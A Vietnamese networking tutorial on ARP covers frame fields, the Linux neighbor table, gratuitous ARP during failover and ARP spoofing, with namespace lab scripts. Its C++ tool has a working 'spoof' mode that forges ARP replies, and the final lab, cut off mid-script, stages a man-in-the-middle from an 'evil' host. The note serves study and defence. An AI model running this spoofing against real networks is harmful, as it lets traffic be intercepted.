# ARP (Address Resolution Protocol)

> Đọc sau [lan.md](../lan.md) và [subnet.md](../subnet/subnet.md) mục 3, nơi máy quyết định gửi thẳng hay gửi qua gateway. Note này nói về bước kế tiếp: tìm MAC của máy kế tiếp từ địa chỉ IP của nó, giữ kết quả trong bảng ARP, và chuyện gì xảy ra khi kết quả đó sai.
>
> Điều đáng ngạc nhiên nhất: ARP tin mọi câu trả lời. Trong lab ở mục 5, một ARP reply giả là đủ để mọi kết nối ra Internet của một laptop đi qua máy `evil` trong cùng LAN, trong khi web trên laptop vẫn chạy như thường. Ngược lại, khi một địa chỉ IP chuyển sang máy khác mà không báo, máy khách tiếp tục gửi nhầm sang máy cũ suốt 51.4 s (mục 4).
>
> Số đo lấy trên Ubuntu 22.04, kernel 6.8, g++ 11.4, glibc 2.35, iproute2 5.15, iputils 20211215, socat 1.7.4 và Wireshark 3.6. Các lab chạy trong network namespace và không cần root.

## 1. Ý chính cần nắm

> Muốn gửi một packet IP qua Ethernet, kernel phải đặt nó trong một frame, và 6 byte đầu của frame là MAC đích. Kernel chỉ biết IP của máy kế tiếp, nên dùng ARP để đổi IP đó ra MAC. ARP hỏi cả LAN bằng một broadcast, và chủ của địa chỉ trả lời bằng unicast. Kết quả nằm trong bảng ARP, và được kiểm tra lại khi lâu không được xác nhận. ARP không có xác thực: máy nào trả lời, kể cả trả lời khi không ai hỏi, cũng được tin.

- **Là gì**: giao thức của RFC 826, chạy thẳng trên Ethernet với EtherType `0x0806`, ánh xạ địa chỉ IPv4 sang MAC. IPv6 dùng NDP thay cho ARP ([subnet.md](../subnet/subnet.md) mục 7).
- **Để làm gì**: để điền MAC đích vào header của frame. Card mạng và switch chuyển frame theo MAC, không đọc IP, nên thiếu MAC đích thì packet không rời được máy. Máy kế tiếp là chính máy đích khi đích cùng subnet, và là gateway khi không.
- **Vì sao có bảng ARP**: hỏi trước mỗi packet thì packet nào cũng kéo theo một broadcast. Bảng ARP giữ câu trả lời, nên chỉ lần đầu là broadcast.

## 2. Request và reply

Mỗi packet IP đi trên LAN đều nằm trong một frame Ethernet. Trước khi gửi, kernel dựng header 14 byte của frame và đặt nó trước packet ([lan.md](../lan.md) mục 2.1). Hình dưới vẽ lúc laptop gửi SYN đầu tiên tới web server `198.51.100.10`: kernel có đủ mọi thứ, trừ MAC đích.

<p align="center">
  <img src="images/arp_why.svg" alt="Frame laptop cần gửi: header Ethernet gồm MAC đích chưa biết, MAC nguồn 02:00:00:00:00:10 của eth0 và EtherType 0x0800, rồi packet IP từ 192.168.1.10 tới 198.51.100.10 mang TCP SYN tới port 80. Bước 1 tra bảng route: 198.51.100.10 đi qua 192.168.1.1 trên eth0. Bước 2 dùng bảng ARP hay ARP request đổi 192.168.1.1 ra 02:00:00:00:00:01, rồi điền vào MAC đích. Card mạng của máy nhận chỉ lấy frame mang MAC của nó hay broadcast, và switch chọn port theo MAC đích">
</p>

Các phần của frame đến từ những chỗ sau:

- **Packet IP** do tầng trên đưa xuống, với IP đích `198.51.100.10`. Nhưng card mạng và switch không đọc IP. Card mạng bỏ mọi frame không mang MAC của nó hay broadcast, còn switch chọn port ra theo MAC đích ([switch.md](../switch/switch.md) mục 2.1).
- **MAC nguồn** là MAC của chính `eth0`, và **EtherType** `0x0800` báo phần sau là IPv4. Kernel tự biết cả hai.
- **Chặng kế tiếp** đến từ bảng route: `default via 192.168.1.1 dev eth0` ([subnet.md](../subnet/subnet.md) mục 3). Bảng route chỉ cho IP của router, không cho MAC.
- **MAC đích** không có sẵn ở đâu. ARP sinh ra để điền đúng 6 byte này, bằng cách đổi IP của chặng kế tiếp ra MAC.

Trong Linux, `ip_finish_output2()` tìm dòng ARP của chặng kế tiếp: gateway của route, hay chính IP đích khi đích nằm ngay trên link ([ip_output.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/ip_output.c#L229-L235), [route.h](https://github.com/torvalds/linux/blob/v6.8/include/net/route.h#L380-L387)). Dòng đó đã có MAC thì kernel chép một header Ethernet làm sẵn lên đầu packet và gửi ngay ([neighbour.h](https://github.com/torvalds/linux/blob/v6.8/include/net/neighbour.h#L537-L542)). Chưa có thì packet chờ trong hàng đợi của dòng đó, và kernel gửi một ARP request ([neighbour.c](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L1221-L1238)). Reply về thì kernel chép MAC vào 6 byte đầu của header, rồi gửi các packet đang chờ ([L1435-L1461](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L1435-L1461), [eth.c](https://github.com/torvalds/linux/blob/v6.8/net/ethernet/eth.c#L99)). Không ai trả lời thì packet bị bỏ, và ứng dụng nhận `EHOSTUNREACH` sau khoảng 3 s ([osi.md](../../model/osi/osi.md) mục 5).

ARP chạy thẳng trên Ethernet, không qua IP. Laptop hỏi MAC của router `192.168.1.1` như sau, khi cả hai cắm vào cùng một switch:

1. Laptop gửi một ARP request, với nội dung "ai có 192.168.1.1 thì báo cho 192.168.1.10". Frame chứa request có MAC đích `ff:ff:ff:ff:ff:ff`, địa chỉ broadcast, nghĩa là gửi cho mọi máy.
2. Frame theo cáp tới switch. Switch học rằng MAC của laptop nằm sau port vừa nhận. Thấy MAC đích là broadcast, nó gửi frame ra mọi port trừ port đó ([switch.md](../switch/switch.md) mục 2.1). Router và máy in đều nhận frame, nhưng chỉ router có `192.168.1.1`.
3. Router trả lời bằng một ARP reply, gửi unicast về MAC của laptop. Switch đã học port của laptop từ chính request, nên chỉ gửi reply ra port đó. Máy in không thấy reply.
4. Laptop ghi cặp IP và MAC vào bảng ARP, rồi gửi packet đang chờ. Router cũng ghi lại laptop, vì nó sắp phải gửi packet ngược lại ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L842-L858)).

Laptop không gửi frame "cho switch". Trong frame không có địa chỉ nào của switch, và switch không đổi byte nào khi chuyển frame đi. Nó chỉ đọc MAC nguồn để học, và MAC đích để chọn port ra. LAN có nhiều switch thì mỗi switch lại flood tiếp, nên broadcast tới mọi máy trong LAN và dừng ở router. Hình dưới vẽ lần hỏi đáp đầu tiên trong lab ở dưới, kể cả việc switch làm với từng frame.

<p align="center">
  <img src="images/arp_resolve.svg" alt="Bốn cột laptop, switch, router và máy in. Bước 1: laptop gửi ARP request tới ff:ff:ff:ff:ff:ff; switch học 02:..:10 ở port plaptop rồi flood ra mọi port trừ plaptop, nên router và máy in đều nhận; router có 192.168.1.1 nên ghi MAC laptop và trả lời, máy in bỏ qua. Bước 2: router gửi ARP reply tới 02:..:10; switch học 02:..:01 ở port prouter, đã biết 02:..:10 ở plaptop nên chỉ gửi reply ra đó, máy in không nhận reply. Bước 3: laptop gửi SYN tới MAC 02:..:01 với IP đích 198.51.100.10, qua switch tới router, router chuyển tiếp ra Internet">
</p>

ARP chỉ hỏi trong LAN. Khi laptop mở một trang web ở `198.51.100.10`, nó không hỏi MAC của web server, vì web server không nằm trong LAN. Nó hỏi MAC của gateway, tức router, rồi gửi packet tới MAC đó với IP đích vẫn là web server ([subnet.md](../subnet/subnet.md) mục 3).

Gói ARP dài 28 byte và nằm ngay sau header Ethernet, với EtherType `0x0806` ([lan.md](../lan.md) mục 2.1). Bốn trường đầu cho biết đang hỏi loại địa chỉ nào. `Hardware type` 1 là Ethernet, `Protocol type` `0x0800` là IPv4, rồi tới độ dài của hai loại địa chỉ đó, 6 và 4 byte. RFC 826 thêm các trường này để ARP chạy được trên nhiều loại mạng, nhưng trong LAN ngày nay chúng gần như luôn là Ethernet và IPv4. `Opcode` 1 là request, 2 là reply.

Phần còn lại là bốn địa chỉ: MAC và IP của người gửi, MAC và IP của máy được hỏi. Request chưa biết MAC của máy được hỏi, nên trường đó để toàn số 0 và frame đi broadcast ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L571-L572), [L635-L638](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L635-L638)). Reply mang MAC cần tìm trong trường MAC người gửi. Hình dưới là từng byte của hai frame đầu tiên trong `laptop.pcap` của lab:

<p align="center">
  <img src="images/arp_header.svg" alt="Bảng từng trường của frame 1 ARP request và frame 2 ARP reply. Header Ethernet 14 byte: Destination ff ff ff ff ff ff broadcast ở request, 02 00 00 00 00 10 của laptop ở reply; Source của laptop ở request, của router ở reply; Type 08 06 là ARP. ARP 28 byte: Hardware type 00 01 Ethernet, Protocol type 08 00 IPv4, Hardware size 06, Protocol size 04, Opcode 00 01 request và 00 02 reply, Sender MAC của laptop ở request và 02 00 00 00 00 01 là MAC cần tìm ở reply, Sender IP, Target MAC toàn số 0 ở request vì chưa biết, Target IP">
</p>

Cả frame chỉ dài 42 byte. Trên cáp thật, card mạng đệm thêm 18 byte số 0 cho đủ 60 byte, rồi thêm FCS, thành frame 64 byte ngắn nhất ([lan.md](../lan.md) mục 2.1). Capture trong lab không có phần đệm, vì veth chuyển frame giữa hai namespace mà không đi qua cáp.

Lab dưới đây dựng một LAN văn phòng `192.168.1.0/24` trên một switch, gồm laptop, máy in và router. Router nối thêm tới một web server ở `198.51.100.10`, đóng vai Internet. Laptop mở trang web, gửi một lệnh in tới máy in ở port 9100, rồi mở trang web lần nữa. Chương trình dưới đây bắt mọi frame trên một interface và ghi ra file pcap, thứ mà tcpdump và Wireshark đọc được. Script bắt ở ba chỗ: interface của laptop, interface của máy in, và link giữa router với web server.

<details>
<summary>Code</summary>

```cpp
// Capture every frame of one interface into a pcap file for tcpdump -r, or send
// one ARP packet. Interfaces are given as namespace:interface.
//   g++ -std=c++17 -O2 -Wall -Wextra arp.cpp -o arp
//   ./arp capture laptop:eth0 3000 laptop.pcap   both directions, for 3000 ms
//   ./arp spoof evil:eth0 192.168.1.10 02:00:00:00:00:10 192.168.1.1
//       tell 192.168.1.10, at 02:00:00:00:00:10, that 192.168.1.1 is at the MAC of evil:eth0
//   ./arp announce srv2:eth0 192.168.1.100
//       tell everyone that 192.168.1.100 is at the MAC of srv2:eth0 (gratuitous ARP)
#include <arpa/inet.h>
#include <fcntl.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <poll.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>

static int open_on(const std::string& where) {   // a packet socket on namespace:interface
    auto colon = where.find(':');
    int home = open("/proc/self/ns/net", O_RDONLY);
    int there = open(("/run/netns/" + where.substr(0, colon)).c_str(), O_RDONLY);
    setns(there, CLONE_NEWNET);
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    sockaddr_ll sll{};
    sll.sll_family = AF_PACKET;
    sll.sll_protocol = htons(ETH_P_ALL);
    sll.sll_ifindex = if_nametoindex(where.substr(colon + 1).c_str());
    bind(fd, reinterpret_cast<sockaddr*>(&sll), sizeof sll);
    setns(home, CLONE_NEWNET);
    close(there);
    close(home);
    return fd;
}

static void capture(const std::string& where, int ms, const char* path) {
    int fd = open_on(where);
    FILE* out = fopen(path, "wb");
    const uint32_t file_header[] = {0xa1b2c3d4, 0x00040002, 0, 0, 65535, 1};   // pcap 2.4, Ethernet
    fwrite(file_header, sizeof file_header, 1, out);
    auto end = std::chrono::steady_clock::now() + std::chrono::milliseconds(ms);
    for (;;) {
        auto left = std::chrono::duration_cast<std::chrono::milliseconds>(end - std::chrono::steady_clock::now());
        pollfd p{fd, POLLIN, 0};
        if (left.count() <= 0 || poll(&p, 1, static_cast<int>(left.count())) <= 0) break;
        static unsigned char frame[65536];
        ssize_t n = recv(fd, frame, sizeof frame, 0);   // outgoing frames come too, like tcpdump
        if (n <= 0) continue;
        timespec now;
        clock_gettime(CLOCK_REALTIME, &now);
        const uint32_t record[] = {static_cast<uint32_t>(now.tv_sec), static_cast<uint32_t>(now.tv_nsec / 1000),
                                   static_cast<uint32_t>(n), static_cast<uint32_t>(n)};
        fwrite(record, sizeof record, 1, out);
        fwrite(frame, n, 1, out);
    }
    fclose(out);
}

// One ARP packet from namespace:interface, with the MAC of that interface as the sender.
static void send_arp(const std::string& where, int op, const unsigned char* to, const char* sender_ip,
                     const unsigned char* target_mac, const char* target_ip) {
    int fd = open_on(where);
    ifreq ifr{};
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", where.substr(where.find(':') + 1).c_str());
    ioctl(fd, SIOCGIFHWADDR, &ifr);
    unsigned char f[60] = {};                    // Ethernet header, then a 28-byte ARP packet
    memcpy(f, to, 6);
    memcpy(f + 6, ifr.ifr_hwaddr.sa_data, 6);
    const unsigned char head[] = {0x08, 0x06, 0, 1, 0x08, 0x00, 6, 4, 0, static_cast<unsigned char>(op)};
    memcpy(f + 12, head, sizeof head);           // ARP over Ethernet for IPv4, then the opcode
    memcpy(f + 22, ifr.ifr_hwaddr.sa_data, 6);
    inet_pton(AF_INET, sender_ip, f + 28);
    memcpy(f + 32, target_mac, 6);
    inet_pton(AF_INET, target_ip, f + 38);
    send(fd, f, sizeof f, 0);
}

int main(int argc, char** argv) {
    if (argc == 5 && !strcmp(argv[1], "capture")) capture(argv[2], atoi(argv[3]), argv[4]);
    if (argc == 6 && !strcmp(argv[1], "spoof")) {   // a reply that claims the address of someone else
        unsigned char victim[6];
        sscanf(argv[4], "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx", &victim[0], &victim[1], &victim[2], &victim[3],
               &victim[4], &victim[5]);
        send_arp(argv[2], 2, victim, argv[5], victim, argv[3]);
    }
    if (argc == 4 && !strcmp(argv[1], "announce")) {   // a request for its own address, to everyone
        const unsigned char everyone[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff}, unknown[6] = {};
        send_arp(argv[2], 1, everyone, argv[3], unknown, argv[3]);
    }
}
```

```bash
#!/bin/bash
# An office LAN 192.168.1.0/24: a laptop, a printer and the router, on one
# switch. The router also links to a web server at 198.51.100.10. The laptop
# opens the web page, sends a print job, then opens the page again. Frames are
# saved to laptop.pcap, printer.pcap and wan.pcap for tcpdump -r. Needs no root:
#   unshare --user --map-root-user --net --mount bash office.sh
set -eu
mount -t tmpfs tmpfs /run                     # private /run/netns for this lab
quiet() {                                     # a namespace whose interfaces send nothing by themselves
    ip netns add $1
    ip netns exec $1 sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv6.conf.default.disable_ipv6=1
    ip -n $1 link set lo up
}
quiet sw
ip -n sw link add br0 type bridge
ip -n sw link set br0 up
for h in router:01:192.168.1.1 laptop:10:192.168.1.10 printer:20:192.168.1.20; do
    IFS=: read n mac ip <<< $h
    quiet $n
    ip link add p$n netns sw type veth peer name eth0 netns $n
    ip -n sw link set p$n master br0 up
    ip -n $n link set eth0 address 02:00:00:00:00:$mac up
    ip -n $n addr add $ip/24 dev eth0
done
quiet web
ip link add eth1 netns router type veth peer name eth0 netns web
ip -n router addr add 198.51.100.1/24 dev eth1;  ip -n router link set eth1 address 02:00:00:00:01:01 up
ip -n web addr add 198.51.100.10/24 dev eth0;    ip -n web link set eth0 address 02:00:00:00:01:10 up
ip -n laptop route add default via 192.168.1.1
ip -n web route add default via 198.51.100.1
ip netns exec router sysctl -qw net.ipv4.ip_forward=1
for n in laptop printer web; do ip netns exec $n sysctl -qw net.ipv4.ip_forward=0; done
while bridge -n sw link show | grep -q 'state disabled'; do sleep 0.1; done
sleep 1                                       # the router-web link reaches the stack up to 1 s late
ip netns exec web socat TCP-LISTEN:80,fork,reuseaddr SYSTEM:'echo HTTP/1.0 200 OK' & web=$!
ip netns exec printer socat -u TCP-LISTEN:9100,fork,reuseaddr OPEN:/dev/null & printer=$!
sleep 0.3

captures=""
for c in laptop:eth0:laptop printer:eth0:printer router:eth1:wan; do   # namespace:interface:file name
    ./arp capture ${c%:*} 2000 ${c##*:}.pcap & captures="$captures $!"
done
sleep 0.2
open_page() { echo "   laptop gets $(ip netns exec laptop socat -T 2 - TCP:198.51.100.10:80 < /dev/null)"; }
echo "== the laptop opens http://198.51.100.10/"
open_page
echo "== the laptop sends a print job to 192.168.1.20 port 9100"
echo "page 1" | ip netns exec laptop socat -u - TCP:192.168.1.20:9100
echo "== the laptop opens the page again"
open_page
wait $captures
echo "== ARP table of the laptop"
ip -n laptop neigh show dev eth0 | sed 's/^/   /'
kill $web $printer
```

</details>

<details>
<summary>Output</summary>

```bash
g++ -std=c++17 -O2 -Wall -Wextra arp.cpp -o arp
unshare --user --map-root-user --net --mount bash office.sh
# -> == the laptop opens http://198.51.100.10/
# ->    laptop gets HTTP/1.0 200 OK
# -> == the laptop sends a print job to 192.168.1.20 port 9100
# -> == the laptop opens the page again
# ->    laptop gets HTTP/1.0 200 OK
# -> == ARP table of the laptop
# ->    192.168.1.20 lladdr 02:00:00:00:00:20 REACHABLE
# ->    192.168.1.1 lladdr 02:00:00:00:00:01 REACHABLE
```

</details>

Mở `laptop.pcap` bằng `wireshark -r laptop.pcap`, rồi lọc `arp || tcp.flags == 0x002` để chỉ thấy ARP và các gói SYN mở kết nối. Hình dưới vẽ lại cửa sổ đó, với chữ và màu do Wireshark giải mã:

<p align="center">
  <img src="images/arp_wireshark.svg" alt="Cửa sổ Wireshark mở laptop.pcap với filter arp hoặc tcp.flags bằng 0x002: frame 1 ARP Who has 192.168.1.1? Tell 192.168.1.10, frame 2 192.168.1.1 is at 02:00:00:00:00:01, frame 3 SYN tới 198.51.100.10, frame 12 và 13 hỏi đáp ARP với máy in 192.168.1.20, frame 14 SYN tới máy in, frame 22 SYN tới web server không cần ARP. Khung chi tiết mở frame 1: Target MAC address 00:00:00_00:00:00 và Target IP address 192.168.1.1">
</p>

Năm điều rút ra:

- **Ra Internet thì hỏi MAC của router.** Frame 1 hỏi `192.168.1.1`, không hỏi `198.51.100.10`. Frame 3 là SYN tới web server, nhưng được gửi tới MAC `02:00:00:00:00:01` của router.
- **Trong LAN thì hỏi thẳng máy đích.** Lệnh in hỏi MAC của `192.168.1.20` (frame 12, 13), rồi gửi SYN thẳng tới máy in (frame 14).
- **Lần sau không hỏi nữa.** Lần mở web thứ hai (frame 22) đi thẳng tới MAC của router đã nhớ. Bảng ARP cuối lab chỉ có router và máy in, không có địa chỉ của web server.
- **Broadcast tới mọi máy, reply thì không.** Capture trên máy in có frame `Who has 192.168.1.1? Tell 192.168.1.10`, dù câu hỏi không dành cho nó. Reply `192.168.1.1 is at 02:00:00:00:00:01` thì không có, vì switch chỉ gửi reply ra port của laptop. Router không phải hỏi lại MAC của laptop, vì request của laptop mang sẵn MAC đó.
- **Mỗi chặng hỏi một lần.** Trên link phía Internet, router tự hỏi `Who has 198.51.100.10? Tell 198.51.100.1` trước khi chuyển SYN đi tiếp ([router.md](../../router/router.md) mục 2.1).

## 3. Bảng ARP

Linux gọi bảng ARP là neighbor table, xem bằng `ip neigh`. Mỗi dòng có một trạng thái. Kernel không tin một MAC mãi mãi: dòng nào lâu không được xác nhận thì bị kiểm tra lại trước khi dùng tiếp ([neighbour.c](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L1082-L1140)):

<div align="center">

| Trạng thái | Ý nghĩa | Chuyển sang |
|:---|:---|:---|
| `INCOMPLETE` | Đã gửi request, chưa có reply | `REACHABLE` khi có reply, `FAILED` sau 3 request cách nhau 1 s |
| `REACHABLE` | Vừa được xác nhận | Hết reachable time, ngẫu nhiên từ 15 tới 45 s: sang `DELAY` nếu vừa có packet gửi đi, sang `STALE` nếu không |
| `STALE` | Có MAC nhưng chưa xác nhận lại | `DELAY` khi có packet cần gửi |
| `DELAY` | Đã gửi packet, chờ tầng trên xác nhận | `PROBE` nếu sau 5 s chưa có xác nhận |
| `PROBE` | Hỏi lại bằng request unicast | `REACHABLE` khi có reply, `FAILED` sau 3 lần hỏi |
| `FAILED` | Không ai trả lời | Packet gửi tới nhận lỗi `EHOSTUNREACH` |

</div>

Các con số trên là mặc định của Linux ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L164-L177), [neighbour.c](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L112-L115), [L1098-L1117](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L1098-L1117)). Xác nhận từ tầng trên thường là ACK của TCP: mỗi ACK làm dữ liệu tiến lên đều xác nhận rằng máy bên kia còn ở đó ([tcp_input.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/tcp_input.c#L3991-L3992)). Reply của ping thì không xác nhận gì. Lần hỏi đầu là broadcast, còn các lần hỏi lại ở `PROBE` là unicast tới MAC đã biết, nên một LAN yên ổn có rất ít broadcast ARP.

> Bảng ARP của Linux mặc định giữ tối đa 1024 dòng (`gc_thresh3`) cho mọi interface cộng lại. Một máy nói chuyện với hơn 1024 máy trong cùng LAN thì kernel báo `neighbor table overflow` và không tạo được dòng mới ([neighbour.c](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L479-L489), [ip-sysctl.rst](https://github.com/torvalds/linux/blob/v6.8/Documentation/networking/ip-sysctl.rst?plain=1#L175-L180)).

## 4. Gratuitous ARP

Gratuitous ARP là ARP mà một máy gửi về địa chỉ của chính nó khi không ai hỏi: một request tới mọi máy, với IP người gửi bằng IP cần hỏi. RFC 5227 mục 2.3 gọi nó là ARP Announcement. Linux nhận gói này để sửa ngay dòng đã có trong bảng, nhưng không tạo dòng mới khi `arp_accept` bằng 0 ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L668-L692), [L921-L924](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L921-L924)).

Nó cần khi một địa chỉ IP chuyển sang máy khác: IP nổi chuyển sang máy dự phòng, máy ảo chuyển sang host khác, hay một card mạng được thay. VRRP gửi gratuitous ARP ngay khi một router trở thành master (RFC 5798 mục 6.4).

Script dưới đây cho máy `pc` ping `192.168.1.100` mỗi 0.1 s. Đó là IP nổi của một dịch vụ chạy trên hai server, và sau 2 s nó chuyển từ `srv1` sang `srv2`, như khi failover. Lần đầu `srv2` không báo gì, lần sau `srv2` gửi một gratuitous ARP bằng chương trình ở mục 2. Script in mỗi lần dòng `192.168.1.100` trong bảng ARP của `pc` đổi.

<details>
<summary>Code</summary>

```bash
#!/bin/bash
# pc pings 192.168.1.100, a floating address that moves from srv1 to srv2 as it
# would on failover. First srv2 says nothing, then srv2 announces the move with
# a gratuitous ARP. Needs no root:
#   unshare --user --map-root-user --net --mount bash garp.sh
set -eu
export LC_ALL=C                               # '.' as the decimal point in printf and awk
mount -t tmpfs tmpfs /run                     # private /run/netns for this lab
quiet() {                                     # a namespace whose interfaces send nothing by themselves
    ip netns add $1
    ip netns exec $1 sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv6.conf.default.disable_ipv6=1
    ip -n $1 link set lo up
}
quiet sw
ip -n sw link add br0 type bridge
ip -n sw link set br0 up
for h in pc:10:192.168.1.10 srv1:11:192.168.1.11 srv2:12:192.168.1.12; do
    IFS=: read n mac ip <<< $h
    quiet $n
    ip netns exec $n sysctl -qw net.ipv4.ip_forward=0
    ip link add p$n netns sw type veth peer name eth0 netns $n
    ip -n sw link set p$n master br0 up
    ip -n $n link set eth0 address 02:00:00:00:00:$mac up
    ip -n $n addr add $ip/24 dev eth0
done
while bridge -n sw link show | grep -q 'state disabled'; do sleep 0.1; done

move() {                                      # move <seconds to watch> <announce: yes or no>
    ip -n srv2 addr del 192.168.1.100/24 dev eth0 2>/dev/null || true
    ip -n srv1 addr add 192.168.1.100/24 dev eth0
    ip -n pc neigh flush dev eth0
    ip netns exec pc ping -D -i 0.1 -c $(( $1 * 10 + 20 )) 192.168.1.100 > ping.log 2>&1 & pinger=$!
    sleep 2
    ip -n srv1 addr del 192.168.1.100/24 dev eth0
    ip -n srv2 addr add 192.168.1.100/24 dev eth0
    if [ $2 = yes ]; then ./arp announce srv2:eth0 192.168.1.100; fi
    local t0=$(date +%s%N) cut=$(date +%s.%N) last="" now el
    while el=$(( ($(date +%s%N) - t0) / 100000000 )); [ $el -lt $(( $1 * 10 )) ]; do
        now=$(ip -n pc neigh show 192.168.1.100 dev eth0 | sed 's/ *$//')
        [ "$now" != "$last" ] && printf '%4d.%d s  %s\n' $((el / 10)) $((el % 10)) "$now"
        last=$now
        sleep 0.1
    done
    wait $pinger || true
    awk -v cut=$cut '/bytes from/ { t = substr($1, 2, length($1) - 2) + 0; if (t < cut) before = t; else if (!after) after = t }
                     END { printf "last reply %.1f s before the move, next one %.1f s after it\n", cut - before, after - cut }' ping.log
}
echo "== 192.168.1.100 moves from srv1 to srv2, srv2 says nothing"
move 60 no
echo "== 192.168.1.100 moves from srv1 to srv2, srv2 sends one gratuitous ARP"
move 3 yes
```

</details>

<details>
<summary>Output</summary>

```bash
unshare --user --map-root-user --net --mount bash garp.sh
# -> == 192.168.1.100 moves from srv1 to srv2, srv2 says nothing
# ->    0.0 s  192.168.1.100 lladdr 02:00:00:00:00:11 REACHABLE
# ->   43.2 s  192.168.1.100 lladdr 02:00:00:00:00:11 STALE
# ->   43.3 s  192.168.1.100 lladdr 02:00:00:00:00:11 DELAY
# ->   48.3 s  192.168.1.100 lladdr 02:00:00:00:00:11 PROBE
# ->   51.4 s  192.168.1.100 lladdr 02:00:00:00:00:12 REACHABLE
# -> last reply 0.0 s before the move, next one 51.4 s after it
# -> == 192.168.1.100 moves from srv1 to srv2, srv2 sends one gratuitous ARP
# ->    0.0 s  192.168.1.100 lladdr 02:00:00:00:00:12 STALE
# ->    0.1 s  192.168.1.100 lladdr 02:00:00:00:00:12 DELAY
# -> last reply 0.1 s before the move, next one 0.0 s after it
```

</details>

<div align="center">

| Cách chuyển địa chỉ | Dòng `192.168.1.100` trong bảng của `pc` | Mất kết nối |
|:---|:---|:---|
| `srv2` không báo gì | MAC của `srv1` thêm 43.2 s, rồi 5 s `DELAY`, 3 s `PROBE`, cuối cùng MAC của `srv2` | 51.4 s |
| `srv2` gửi một gratuitous ARP | MAC của `srv2` ngay lập tức | Không mất ping nào |

</div>

Ba điều rút ra:

- **Không báo thì `pc` gửi nhầm tới hết reachable time.** Mọi echo request đều tới `srv1`, máy không còn giữ địa chỉ đó. Reply của ping không xác nhận gì, nên dòng vẫn ở `REACHABLE` suốt 43.2 s. Sau đó `pc` hỏi lại 3 lần bằng unicast tới MAC cũ, `srv1` không trả lời, và chỉ lần hỏi broadcast sau đó mới tới `srv2`.
- **Thời gian mất kết nối là ngẫu nhiên.** Reachable time nằm trong khoảng 15 tới 45 s, cộng 5 s `DELAY` và 3 s `PROBE`. Cùng một lần failover có thể mất từ khoảng 23 tới 53 s.
- **Một gratuitous ARP sửa ngay.** Dòng chuyển sang MAC của `srv2` ở trạng thái `STALE`, vì request broadcast không xác nhận được máy còn sống. Nhưng ping kế tiếp đã đi đúng, và không ping nào mất.

## 5. Giả mạo ARP (ARP spoofing)

ARP không có xác thực. Linux nhận một reply sửa MAC của dòng đã có, miễn là dòng đó không vừa được cập nhật trong `locktime`, mặc định 1 s ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L886-L936)). `arp_accept` bằng 0 chỉ chặn việc tạo dòng mới từ ARP mà máy không hề hỏi. Dòng đã có thì vẫn bị ghi đè.

Lab dưới đây dùng lại LAN văn phòng ở mục 2, thêm một máy `evil` ở `192.168.1.66`. `evil` gửi đúng một ARP reply giả tới laptop, nói rằng địa chỉ `192.168.1.1` của router ở MAC của `evil`. Lần đầu `evil` không chuyển tiếp packet. Lần sau `evil` bật `ip_forward` như một router. Script bắt frame trên laptop và trên `evil`.

<details>
<summary>Code</summary>

```bash
#!/bin/bash
# The office LAN of office.sh, plus evil at 192.168.1.66. evil tells the laptop
# that the router's address 192.168.1.1 is at evil's MAC, first with forwarding
# off, then on. Frames are saved to laptop.pcap and evil.pcap for tcpdump -r or
# Wireshark. Needs no root:
#   unshare --user --map-root-user --net --mount bash spoof.sh
set -eu
mount -t tmpfs tmpfs /run                     # private /run/netns for this lab
quiet() {                                     # a namespace whose interfaces send nothing by themselves
    ip netns add $1
    ip netns exec $1 sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv6.conf.default.disable_ipv6=1
    ip -n $1 link set lo up
}
quiet sw
ip -n sw link add br0 type bridge
ip -n sw link set br0 up
for h in router:01:192.168.1.1 laptop:10:192.168.1.10 evil:66:192.168.1.66; do
    IFS=: read n mac ip <<< $h
    quiet $n
    ip link add p$n netns sw type veth peer name eth0 netns $n
    ip -n sw link set p$n master br0 up
    ip -n $n link set eth0 address 02:00:00:00:00:$mac up
    ip -n $n addr add $ip/24 dev eth0
done
quiet web
ip link add eth1 netns router type veth peer name eth0 netns web
ip -n router addr add 198.51.100.1/24 dev eth1;  ip -n router link set eth1 address 02:00:00:00:01:01 up
ip -n web addr add 198.51.100.10/24 dev eth0;    ip -n web link set eth0 address 02:00:00:00:01:10 up
for n in laptop evil; do ip -n $n route add default via 192.168.1.1; done
ip -n web route add default via 198.51.100.1
ip netns exec router sysctl -qw net.ipv4.ip_forward=1
for n in laptop evil web; do ip netns exec $n sysctl -qw net.ipv4.ip_forward=0; done
ip netns exec evil sysctl -qw net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.eth0.send_redirects=0
while bridge -n sw link show | grep -q 'state disabled'; do sleep 0.1; done
sleep 1                                       # the router-web link reaches the stack up to 1 s late
ip netns exec web socat TCP-LISTEN:80,fork,reuseaddr SYSTEM:'echo HTTP/1.0 200 OK' & web=$!
sleep 0.3

captures=""
for c in laptop:eth0:laptop evil:eth0:evil; do   # namespace:interface:file name
    ./arp capture ${c%:*} 7000 ${c##*:}.pcap & captures="$captures $!"
done
sleep 0.2
open_page() {
